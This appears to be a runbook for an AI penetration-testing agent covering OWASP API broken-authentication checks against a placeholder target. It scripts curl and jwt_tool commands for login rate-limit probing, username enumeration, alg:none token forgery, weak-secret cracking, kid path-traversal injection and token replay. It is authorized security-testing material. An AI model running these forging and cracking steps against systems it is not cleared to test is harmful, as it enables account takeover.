---
name: API2 — Broken Authentication
item: API2
description: Auth weaknesses — liveness-gated login testing, credential stuffing, JWT flaws, token forging, and fail-open binding checks.
agents: [pensieve-tester]
pack: owasp-api-v4
---

## Tools

curl, jwt_tool, jq

## Steps

All traffic via the engagement proxy; placeholder targets only; obey the
PROJECT.md intensity limit (login bursts are rate-paced per
reference/param-profiles.md — STEALTH/NORMAL/AGGRESSIVE, never a flood).
Accounts/tokens from the ACCOUNTS.md matrix. The auth-surface rules below
mirror the web/asvs-l2 auth lane (V2-AUTH-LIVE..V2-AUTH-MFA runbooks).

```sh
export PROXY=http://127.0.0.1:8080

# 1. LIVENESS GATE — before ANY auth-surface conclusion on the login/API-auth
#    endpoint, assert the request produced a genuine auth-stage marker (the
#    app's real error code / stage transition in the BODY — status codes lie).
#    A raw naive POST without the client crypto is SILENTLY IGNORED by
#    crypto-gated logins (the page/endpoint just re-renders): a negative
#    naive-POST burst is INVALID evidence. Capture the app's genuine login
#    request once (browser/app replay through the proxy), note the marker,
#    then replay your probe shape and grep for it:
curl -sS -x "$PROXY" -o api2-live-$TS.json -w 'liveness status=%{http_code}\n' \
  -H 'Content-Type: application/json' \
  -d '{"username":"nosuchuser-xyz","password":"x","<crypto fields from the genuine request>":""}' \
  https://$TARGET/api/login
jq -r '.. | objects | to_entries[]? | select(.key|test("error|stage|code";"i")) | "\(.key)=\(.value)"' api2-live-$TS.json
# No marker => STOP: every negative on this shape is INVALID evidence until
# the genuine request (with its client crypto) is re-derived from the app.

# 2. Login rate limiting on the GENUINE path — 10 rapid logins with a
#    NONEXISTENT username (never a real account; single-attempt-then-stop
#    when touching real credentials). Count distinct statuses + timing:
for i in $(seq 1 10); do
  curl -sS -x "$PROXY" -o /dev/null \
    -w "try=$i status=%{http_code} time=%{time_total}\n" \
    -H 'Content-Type: application/json' \
    -d '{"username":"nosuchuser-'"$i"'-xyz","password":"x","<crypto fields>":"<genuine>"}' \
    https://$TARGET/api/login
  sleep 2   # pacing — tighten/loosen per intensity profile, never remove
done | tee api2-rate-table.txt
grep -o 'status=[0-9]*' api2-rate-table.txt | sort | uniq -c    # distinct statuses
# FINDING only if LIVE-first AND no 429/403/captcha/lockout marker AND flat timing.

# 3. User-enumeration differential — existing vs nonexistent username at the
#    SAME auth stage, one wrong-password attempt on the real account.
#    Compare response BYTES, not status codes; report the oracle only with a
#    body-quoted differential:
curl -sS -x "$PROXY" -o api2-enum-exists.json \
  -w 'exists status=%{http_code} bytes=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<ACCOUNTS row>","password":"<wrong-once>","<crypto fields>":"<genuine>"}' \
  https://$TARGET/api/login
curl -sS -x "$PROXY" -o api2-enum-nosuch.json \
  -w 'nosuch status=%{http_code} bytes=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  -d '{"username":"nosuchuser-xyz","password":"<wrong-once>","<crypto fields>":"<genuine>"}' \
  https://$TARGET/api/login
diff <(jq -S 'del(.requestId,.timestamp)' api2-enum-exists.json) \
     <(jq -S 'del(.requestId,.timestamp)' api2-enum-nosuch.json)

# 4. Per-account MFA — MFA enforcement differs per account/role; a
#    single-account verdict generalizes wrongly. Walk the login for EVERY
#    ACCOUNTS.md row (MFA columns: channel, code lifetime, lockout policy)
#    and record which accounts enforce step-up before session issuance.
#    OTP economy per reference/otp-relay.md: chain before you ask, consume
#    each code exactly once, never burn a second code on a re-prompt.
#    (One walk per row: same curl as step 1 with that row's vault creds,
#    then jq for otp/mfa/challenge/step markers as in step 1.)

# 5. JWT weaknesses on every bearer token seen (alg=none, weak secret, kid, expiry)
jwt_tool -P "$PROXY" "$TOKEN_A"                         # scan/decode
jwt_tool -P "$PROXY" "$TOKEN_A" -X a                    # alg:none forgery
jwt_tool -P "$PROXY" "$TOKEN_A" -C -d jwt.secrets.list  # weak-secret crack (local wordlist)
jwt_tool -P "$PROXY" "$TOKEN_A" -I -pc kid -pv "../../../dev/null"  # kid injection

# 6. Submit a forged/altered token to the protected endpoint and read the result
curl -sS -x "$PROXY" -o forged.json -w 'forged status=%{http_code}\n' \
  -H "Authorization: Bearer $FORGED_TOKEN" https://$TARGET/api/me

# 7. Token-forger / fail-open lane — does the verify/accept endpoint enforce
#    binding (IP/UA/session), or accept a valid-shaped but unbound token?
curl -sS -x "$PROXY" -o nobind.json -w 'no-binding status=%{http_code}\n' \
  -H "Authorization: Bearer $TOKEN_A" https://$TARGET/api/me   # binding header omitted
curl -sS -x "$PROXY" -o loggedout.json -w 'post-logout status=%{http_code}\n' \
  -H "Authorization: Bearer $TOKEN_A" https://$TARGET/api/me   # replay AFTER logout

# 8. API key in URL / wrong audience
curl -sS -x "$PROXY" -w 'key-in-url status=%{http_code}\n' -o /dev/null \
  "https://$TARGET/api/data?api_key=$API_KEY"
```

## Expected Evidence

The liveness marker capture (`api2-live-$TS.json` + the marker key=value
line), the rate-limit table (`api2-rate-table.txt` with distinct statuses
and timing), the enumeration pair (`api2-enum-exists.json` /
`api2-enum-nosuch.json` with `bytes=` lines and the stripped diff), the
per-account MFA verdict table (one row per ACCOUNTS.md account), jwt_tool
output per token (alg/secret/kid/expiry verdicts), and saved
`forged.json` / `nobind.json` / `loggedout.json` request-response pairs.
Every artifact cites an evidence-ledger id.

## Pass/Fail

Liveness gates everything: auth-surface negatives from a shape that never
showed the auth-stage marker are INVALID evidence — record the crypto gate
and re-derive the genuine request instead of concluding. FINDING if any of:
10 LIVE-path rapid logins show no rate limit/lockout (single repeated
same-stage failure, no 429/403/captcha marker, flat timing); a body-quoted
enumeration differential at the same stage; an account whose role touches
sensitive functions reaches a session with no MFA step-up (check EVERY
account row — a single-account verdict generalizes wrongly); a
forged/alg-none/weak-secret token is accepted (200 on a protected route); a
token is accepted after logout; a valid-shaped unbound token is accepted
when the binding claim/header is missing (fail-open); or an API key rides
in the URL and is honoured. PASS if the LIVE-gated lanes show rate limiting,
byte-identical (nonce-stripped) login bodies, per-account step-up wherever
the design promises it, and forged/unbound/post-logout tokens are rejected
(401/403). File per templates/FINDING.md.
